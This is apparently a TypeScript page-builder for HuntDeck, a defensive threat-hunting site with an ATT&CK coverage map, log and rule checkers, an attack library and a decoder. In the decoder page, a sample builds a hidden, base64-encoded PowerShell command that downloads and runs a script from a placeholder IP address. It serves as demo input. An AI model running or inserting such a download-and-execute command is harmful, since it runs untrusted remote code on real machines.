    path: 'coverage/', title: 'ATT&CK map', wide: true, description: 'How many public detection rules watch each MITRE ATT&CK technique, and which techniques real attackers used.',
    body: `${heading('ATT&amp;CK map', 'ATT&amp;CK is a public list of the things attackers do. A darker box has more public rules. A dot means a rule caught it in a real report.')}
<p class="legend-row"><span><i class="h0"></i>No rule</span><span><i class="h1"></i>1 to 4</span><span><i class="h2"></i>5 to 19</span><span><i class="h3"></i>20 to 59</span><span><i class="h4"></i>60 or more</span><span><i class="dot"></i>Seen in reports</span></p>
<div class="matrix">${attack.tactics.map(([key, name]) => {
      const column = techniques.filter(([, technique]) => technique.tactics.includes(key)).sort(([a], [b]) => (ruleIndex.get(b)?.length ?? 0) - (ruleIndex.get(a)?.length ?? 0) || a.localeCompare(b))
      return `<section><h2>${escape(name)}</h2><p class="meta">${column.filter(([id]) => ruleIndex.has(id)).length} of ${column.length} have a rule</p>${column.map(([id, technique]) => {
        const n = ruleIndex.get(id)?.length ?? 0
        const text = `${escape(technique.name)}<small>${n ? `${n} ${plural(n, 'rule')}` : 'No rule'}</small>`
        return n ? `<a class="cell h${heat(n)}${seen.has(id) ? ' seen' : ''}" href="{root}techniques/${id}/" title="${id}">${text}</a>` : `<span class="cell h0" title="${id}">${text}</span>`
      }).join('')}</section>`
    }).join('')}</div>
<p class="meta">The count covers rules for programs, scripts, files, the registry and pipes. Rules for cloud, network and identity logs are not included, so an empty box can still be covered elsewhere. Many rules do not mean good coverage. ATT&amp;CK version ${escape(attack.version)}. <a href="{root}api/navigator.json" download>Download for ATT&amp;CK Navigator</a>.</p>`,
  }, ...reach.map(([id, technique]): Page => {
    const own = ruleIndex.get(id)!.sort((a, b) => Number(a.set === 'hunting') - Number(b.set === 'hunting') || SEVERITY[b.level] - SEVERITY[a.level] || a.title.localeCompare(b.title))
    const items = seen.get(id) ?? []
    const subs = Object.entries(attack.techniques).filter(([sub]) => sub.startsWith(`${id}.`) && own.some(rule => rule.techniques.includes(sub)))
    return {
      path: `techniques/${id}/`, title: `${id} ${technique.name}`, description: `Public detection rules and real attacker commands for ATT&CK technique ${id}, ${technique.name}.`,
      body: `<p class="crumbs"><a href="{root}coverage/">ATT&amp;CK map</a> / ${attack.tactics.filter(([key]) => technique.tactics.includes(key)).map(([, name]) => escape(name)).join(', ')}</p>
${heading(`${escape(technique.name)} <small>${id}</small>`, `${own.length} public ${plural(own.length, 'rule')}. ${items.length ? `${items.length} attacker ${plural(items.length, 'command')} matched one of them.` : 'No command from the reports matched one of them.'}`)}
<p>${link(`https://attack.mitre.org/techniques/${id}/`, 'Description on attack.mitre.org')}${subs.length ? `. Includes ${subs.map(([sub, entry]) => `${escape(entry.name)} (${sub})`).join(', ')}` : ''}.</p>
${items.length ? `<h2>Attacker commands</h2>${commandList(items.slice(0, 15))}` : ''}
<h2>Rules</h2><ul class="rules boxed">${own.slice(0, 20).map(rule => ruleRow(rule, commit)).join('')}</ul>
${own.length > 20 ? `<p><a class="more-link" href="{root}rules/?technique=${id}">See all ${own.length} in the rule list${icon('arrow')}</a></p>` : ''}`,
    }
  })]
}

const select = (name: string, label: string, options: [string, string][]): string =>
  `<label><span class="visually-hidden">${label}</span><select name="${name}" aria-label="${label}"><option value="">${label}</option>${options.map(([value, text]) => `<option value="${value}">${text}</option>`).join('')}</select></label>`
const PLATFORMS: [string, string][] = [['windows', 'Windows'], ['linux', 'Linux'], ['macos', 'macOS']]

const LOGS: [Category, string, string][] = [
  ['process_creation', 'Command lines', 'Every program that starts, with its full command. The most useful log for hunting.'],
  ['ps_script', 'PowerShell scripts', 'The text of scripts, including those that were encoded or never saved to disk.'],
  ['registry', 'Registry changes', 'Writes to the Windows settings database, where attackers switch off tools and stay after a reboot.'],
  ['pipe_created', 'Named pipes', 'A Windows channel between programs. Attack frameworks often leave a recognizable name.'],
]
const LOG_NOTES: Record<string, string> = { process_creation: 'command.windows', ps_script: 'script.windows', registry: 'registry.windows', pipe_created: 'pipe.windows' }

/** How many attacks each combination of logs shows, and how many a rule would catch in it. */
export function loggingData({ tracked, rules }: SiteData): { total: number; order: string[]; groups: [number, number, number][] } {
  const order = LOGS.map(([category]) => category as string)
  const category = new Map(rules.map(rule => [rule.id, rule.category]))
  const bit = (name: string | undefined): number => { const i = order.indexOf(name ?? ''); return i < 0 ? 0 : 1 << i }
  const groups = new Map<string, number>()
  for (const b of tracked) {
    const visible = eventsFor(b.artifact).reduce((mask, event) => mask | bit(event.category), 0)
    const caught = b.verdict.hits.filter(isAlerting).reduce((mask, rule) => mask | bit(category.get(rule.id)), 0)
    groups.set(`${visible},${caught}`, (groups.get(`${visible},${caught}`) ?? 0) + 1)
  }
  return { total: tracked.length, order, groups: [...groups].map(([key, n]) => { const [visible, caught] = key.split(',').map(Number); return [visible!, caught!, n] }) }
}

function ownPages(data: SiteData): Page[] {
  const { stats, rules, commit, knowledge } = data
  const library = new Map(rules.map(rule => [rule.id, rule]))
  const start = firstRules(data)
  const example = Object.values(data.queries).find(query => /Copy From Or To Admin|Nltest\.EXE$/i.test(query.title)) ?? Object.values(data.queries)[0]
  const exampleText = example ? queryFile(example.title, [example], commit) : ''
  const covers = start.reduce((n, item) => n + item.adds, 0)
  const logging = loggingData(data)
  return [
    {
      path: 'logs/', title: 'Check my logs', script: 'logs.js',
      description: 'Open an exported log and see which commands match public detection rules or real attacks. It runs in your browser and uploads nothing.',
      body: `${heading('Check my logs', 'Open an exported log. HuntDeck tests every command in it against public detection rules and against commands from real attacks, then shows what to look at first.')}
${modes('logs/')}
<div class="checker"><label class="visually-hidden" for="input">Log lines</label><textarea id="input" rows="6" spellcheck="false" autocapitalize="off" autocomplete="off" placeholder="Drop a CSV or JSON file here, or paste log lines"></textarea>
<div class="checker-bar"><label class="primary file">Open a file<input type="file" id="file" accept=".csv,.tsv,.json,.jsonl,.ndjson,.txt,.log,.evtx"></label><button id="run" type="button" class="ghost">Check pasted text</button><button id="sample" type="button" class="ghost">Try a sample log</button>${select('platform', 'Detect system', PLATFORMS).replace('<select ', '<select id="platform" ')}</div></div>
<p class="meta private" id="status" role="status">The log stays on your computer. HuntDeck has no server to send it to.</p>
<section id="output" aria-live="polite"></section>
<section><h2>How to get a log file</h2><p>Any table with a column of command lines works. Column names from these sources are recognized.</p>
<dl class="advice card"><dt>Microsoft Defender XDR</dt><dd>In advanced hunting, open the <code>DeviceProcessEvents</code> table for the days you want and choose Export.</dd>
<dt>Sysmon or Security 4688</dt><dd>Export from your SIEM as CSV or JSON. Event 4688 needs the command line setting switched on.</dd>
<dt>Splunk, Elastic, others</dt><dd>Export process events as CSV or JSON. Include the command, the program, the parent program, the computer, the user and the time.</dd>
<dt>One Windows computer</dt><dd>Run this in PowerShell as administrator, then open the file it writes. It reads Sysmon events. Sysmon must be installed.<pre><code>Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; Id=1} -MaxEvents 20000 | Select-Object TimeCreated,MachineName,Message | Export-Csv sysmon.csv -NoTypeInformation</code></pre></dd></dl>
<p>No match does not mean the log is clean. It means that no public rule and no reported command matched.</p></section><noscript><p>This page needs JavaScript.</p></noscript>`,
    },
    {
      path: 'my-rules/', title: 'Check my rules', script: 'ownrules.js',
      description: `Test your own KQL or Sigma rules against ${stats.behaviours} commands from real attacks, and see which public rules to switch on first.`,
      body: `${heading('Check my rules', `Open your KQL queries or Sigma rules. HuntDeck tests them against ${number(stats.behaviours)} commands from real attacks, then shows what they catch, what they miss and which rules to add.`)}
${modes('my-rules/')}
<div class="checker"><label class="visually-hidden" for="input">KQL or Sigma rules</label><textarea id="input" rows="7" spellcheck="false" autocapitalize="off" autocomplete="off" placeholder="Paste a KQL query or a Sigma rule, or drop files here"></textarea>
<div class="checker-bar"><button id="run" type="button" class="primary">Check</button><label class="ghost file">Open files<input type="file" id="file" multiple accept=".kql,.kusto,.yml,.yaml,.md,.txt,.csv,.json"></label><label class="ghost file">Open a folder<input type="file" id="folder" webkitdirectory></label></div></div>
<p class="meta private" id="status" role="status">Your rules stay on your computer. HuntDeck has no server to send them to.</p>
<div class="examples"><span class="meta">Try it:</span><button type="button" class="chip" data-example="${escape(exampleText)}">A KQL query</button><button type="button" class="chip" data-example="${start.slice(0, 5).map(item => item.id).join('\n')}">Five public Sigma rules, by ID</button></div>
<details class="more"><summary>Which KQL can be tested?</summary><p>Filters on <code>DeviceProcessEvents</code>, <code>DeviceRegistryEvents</code>, <code>DeviceFileEvents</code> and <code>SecurityEvent</code> 4688, as text or as Microsoft Sentinel rule files. A query with a join, a union or a limit on a count needs many events, so HuntDeck tells you it was not tested. It never rewrites your query.</p></details>
<section id="output" aria-live="polite"></section>
<section><h2>No rules yet? Switch on these 25 first</h2>
<p>These ${start.length} public rules catch ${number(covers)} of the ${number(stats.outcomes.fires)} attacker commands that any public rule would alert on. They are in order: each one adds the most to those above it. The order reflects the reports collected here, and some rules will need tuning on your network.</p>
<div class="actions"><a class="primary" href="{root}kql/first-25.kql" download>Download these as KQL</a></div>
<ol class="rules boxed">${start.map(({ id, adds }) => ruleRow(library.get(id)!, commit, `Adds ${adds} ${plural(adds, 'command')}.`)).join('')}</ol></section><noscript><p>Testing your own rules needs JavaScript.</p></noscript>`,
    },
    {
      path: 'logging/', title: 'Check my logging', script: 'logging.js',
      description: 'Tick the logs you collect and see how many real attacker commands you would be able to see.',
      body: `${heading('Check my logging', 'A rule cannot catch what was never recorded. Tick the logs you collect to see how much of a real attack you would be able to see.')}
${modes('logging/')}
<div class="stats" data-logging="${escape(JSON.stringify(logging))}" aria-live="polite"><div class="stat"><b id="seen">${number(logging.groups.reduce((n, [visible, , size]) => n + (visible & 1 ? size : 0), 0))}</b><span>of ${number(stats.behaviours)} attacker commands visible in your logs</span></div><div class="stat"><b id="caught">${number(logging.groups.reduce((n, [, caught, size]) => n + (caught & 1 ? size : 0), 0))}</b><span>would raise an alert, with every public rule switched on</span></div><div class="stat"><b id="blind">${number(logging.groups.reduce((n, [visible, , size]) => n + (visible & 1 ? 0 : size), 0))}</b><span>leave no trace you could search</span></div></div>
${LOGS.map(([category, title, text], i) => { const note = knowledge.all.telemetry[LOG_NOTES[category]!]!; return `<div class="card log"><label class="switch"><input type="checkbox" data-log="${category}"${i ? '' : ' checked'}><strong>${title}</strong></label><p>${text}</p><p class="meta" data-adds></p><details><summary>How to collect it</summary><ul>${note.sources.map(source => `<li>${escape(source)}</li>`).join('')}</ul><p>${escape(note.gap)}</p></details></div>` }).join('')}
<p class="meta">The count covers what reports quote, which is mostly command lines. Registry keys count as visible when they are written, because these logs do not show reads. Network, cloud and sign-in logs matter as well, and HuntDeck does not measure them. Your ticks are saved in this browser.</p><noscript><p>Changing the boxes needs JavaScript.</p></noscript>`,
    },
  ]
}

function toolPages(data: SiteData): Page[] {
  const { stats, tracked, rules, reports } = data
  return [
    {
      path: 'check/', title: 'Check a command', script: 'check.js',
      description: 'Test commands or a whole threat report against public detection rules, in your browser.',
      body: `${heading('Check a command', 'Paste one command, a list, or the full text of a threat report. HuntDeck finds the commands and tests each one.')}
${modes('check/')}
${checker(8, '')}<section id="output" aria-live="polite"><div class="empty">${icon('check')}<p>Results appear here.</p></div></section>
<noscript><p>This page needs JavaScript. The same engine runs from the command line.</p></noscript>`,
    },
    ...ownPages(data),
    {
      path: 'behaviors/', title: 'Attack library', script: 'library.js', wide: true,
      description: 'Commands from real attacks, each tested against public detection rules.',
      body: `${heading('Attack library', `${number(stats.behaviours)} commands that attackers ran, taken from public reports and tested against public detection rules.`)}
<form id="filters" class="filters" hidden><input name="q" type="search" placeholder="Search commands, reports or rules" aria-label="Search" autocomplete="off">${select('platform', 'Any platform', PLATFORMS)}${select('sort', 'Most interesting first', [['new', 'Newest first'], ['reports', 'Most reported first']])}<input type="hidden" name="outcome"><input type="hidden" name="technique"><input type="hidden" name="rule"></form>
<div class="tabs" id="tabs" hidden><button type="button" data-outcome="">All</button>${ORDER.map(o => `<button type="button" data-outcome="${o}" title="${MEANING[o]}">${LABEL[o]} <b></b></button>`).join('')}</div>
<p class="meta" id="shown" role="status"></p><div id="results">${commandList(tracked.slice(0, 40))}</div>
<noscript><p>The first 40 are shown. The full list is available as <a href="{root}api/behaviors.json">JSON</a>.</p></noscript>`,
    },
    {
      path: 'rules/', title: 'KQL and Sigma rules', script: 'rules.js', wide: true,
      description: `Search ${rules.length} public detection rules and copy them as KQL for Microsoft Defender or as Sigma.`,
      body: `${heading('KQL and Sigma rules', `Search ${number(rules.length)} public rules by what you want to detect. ${number(Object.keys(data.queries).length)} of them have a KQL version for Microsoft Defender, tested in Microsoft\'s query engine.`)}
<form id="filters" class="filters" hidden><input name="q" type="search" placeholder="Try shadow copies, LSASS or AnyDesk" aria-label="Search" autocomplete="off">${select('level', 'Any severity', [['critical', 'Critical'], ['high', 'High'], ['medium', 'Medium'], ['low', 'Low']])}${select('platform', 'Any platform', PLATFORMS)}<label class="check"><input type="checkbox" name="kql" value="1">Has KQL</label><label class="check"><input type="checkbox" name="seen" value="1">Matches a real attack</label><input type="hidden" name="technique"></form>
<div class="actions"><p class="meta" id="shown" role="status">Loading rules</p><button type="button" class="ghost" id="save" hidden>Download these as KQL</button></div><div id="results"></div><noscript><p>This page needs JavaScript. The rules are on <a href="https://github.com/SigmaHQ/sigma">GitHub</a>.</p></noscript>`,
    },
    {
      path: 'list/', title: 'My hunt list', script: 'list.js',
      description: 'Collect commands, take notes and export a hunt plan. Stored in your browser only.',
      body: `${heading('My hunt list', 'Commands you chose to look for. Tick them off, write down what you found and export the result. The list stays in this browser.')}
<div id="list"><div class="empty">${icon('list')}<p>Nothing here yet.</p><p>Use <strong>Add to hunt list</strong> on any command, or <a href="{root}hunts/">start from a ready-made hunt</a>.</p></div></div>
<noscript><p>This page needs JavaScript.</p></noscript>`,
    },
    {
      path: 'toolbox/', title: 'Decoder', script: 'toolbox.js',
      description: 'Decode commands, extract and defang indicators, and convert timestamps in your browser.',
      body: `${heading('Decoder', 'Paste anything suspicious. HuntDeck decodes it, pulls out the indicators and converts timestamps. It all happens in your browser.')}
<div class="checker"><label class="visually-hidden" for="input">Text</label><textarea id="input" rows="7" spellcheck="false" autocapitalize="off" autocomplete="off" placeholder="An encoded command, a log line, a list of addresses or a timestamp"></textarea></div>
<div class="examples"><span class="meta">Try one:</span><button type="button" class="chip" data-example="powershell.exe -nop -w hidden -enc ${Buffer.from("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')", 'utf16le').toString('base64')}">Encoded PowerShell</button><button type="button" class="chip" data-example="The implant calls hxxps://cdn[.]example[.]net/u.php and 203.0.113.7, then drops 3f2b8f0c1d4e5a6978b0c1d2e3f40516 (CVE-2025-54309).">Text from a report</button><button type="button" class="chip" data-example="134108352000000000">Windows timestamp</button></div>
<div id="output"><div class="empty">${icon('toolbox')}<p>Results appear here.</p></div></div><noscript><p>This page needs JavaScript.</p></noscript>`,
    },
    {
      path: 'reports/', title: 'Threat reports', script: 'filter.js', description: `${reports.length} public threat reports and how many of their commands public rules catch.`,
      body: `${heading('Threat reports', `${reports.length} public reports from ${stats.sources} publishers, newest first. Open one to see which of its commands public rules miss.`, finder('Filter reports'))}
${reportRows([...reports].sort((a, b) => b.published.localeCompare(a.published) || a.id.localeCompare(b.id)), data)}`,
    },
    { path: 'replay/', title: 'Moved', description: 'This page has moved.', redirect: 'check/', body: '<h1>This page has moved</h1><p><a href="{root}check/">Check a command</a></p>' },
  ]
}

const minutes = (text: string): number => Math.max(1, Math.round(text.replace(/\]\([^)]+\)|```[\s\S]*?```/g, ' ').split(/\s+/).length / 220))
const nextPosts = (briefs: StoredBrief[], current: StoredBrief): string => {
  const others = briefs.filter(brief => brief !== current).slice(0, 3)
  return others.length ? `<section><h2>More from the blog</h2>${briefCards(others)}</section>` : ''
}

export function allPages(data: SiteData, texts: Record<string, string>): Page[] {
  const { briefs, tracked, reports } = data
  const article = (source: string): string => `<div class="article">${markdown(source)}</div>`
  return [
    home(data), triagePage(data), ...accuracyPage(data), ...toolPages(data), ...huntPages(data), ...programPages(data), ...coveragePages(data),
    {
      path: 'briefs/', title: 'Blog', description: 'What attackers did, what normal looks like and which rules notice.',
      body: `${heading('Blog', `Published by <a href="${escape(data.site.author.url)}">${escape(data.site.author.name)}</a>. What attackers did in a recent report, what normal looks like, and which rules notice. Follow by <a href="{root}feed.xml">RSS</a>.`)}${briefCards(briefs)}`,
    },
    ...briefs.map((brief): Page => ({
      path: `briefs/${brief.slug}/`, title: brief.title, description: brief.description, article: { published: brief.date },
      body: `<p class="crumbs"><a href="{root}briefs/">Blog</a></p><article class="article"><h1>${escape(brief.title)}</h1><p class="byline">Published by <a href="${escape(data.site.author.url)}" rel="author">${escape(data.site.author.name)}</a>, <time datetime="${brief.date}">${longDate(brief.date)}</time>. ${minutes(brief.body)} min read</p>${markdown(brief.body)}</article>${nextPosts(briefs, brief)}`,
    })),
    ...tracked.map(b => behaviourPage(b, data)),
    ...reports.map(report => reportPage(report, data)),
    { path: 'guide/', title: 'Guide', description: 'What HuntDeck does and how to use it, in plain words.', body: article(texts.guide!) },
    { path: 'method/', title: 'How it works', description: 'How HuntDeck turns a threat report into results against public Sigma rules.', body: article(texts.method!) },
    { path: 'connect/', title: 'Add HuntDeck to your SIEM', description: 'Check a command with a right-click in Defender, Sentinel, Splunk or Elastic.', body: article(texts.connect!) },
    { path: 'compare/', title: 'How it compares', description: 'When to use HuntDeck, and when another tool is the better choice.', body: article(texts.compare!) },
    { path: 'about/', title: 'About', description: 'What HuntDeck is, what it is not, and who it depends on.', body: article(texts.about!) },
    { path: '404.html', title: 'Not found', description: 'This page does not exist.', body: '<h1>Page not found</h1><p class="lede">This address does not exist. <a href="{root}">Go to the home page</a>.</p>' },
  ]
}
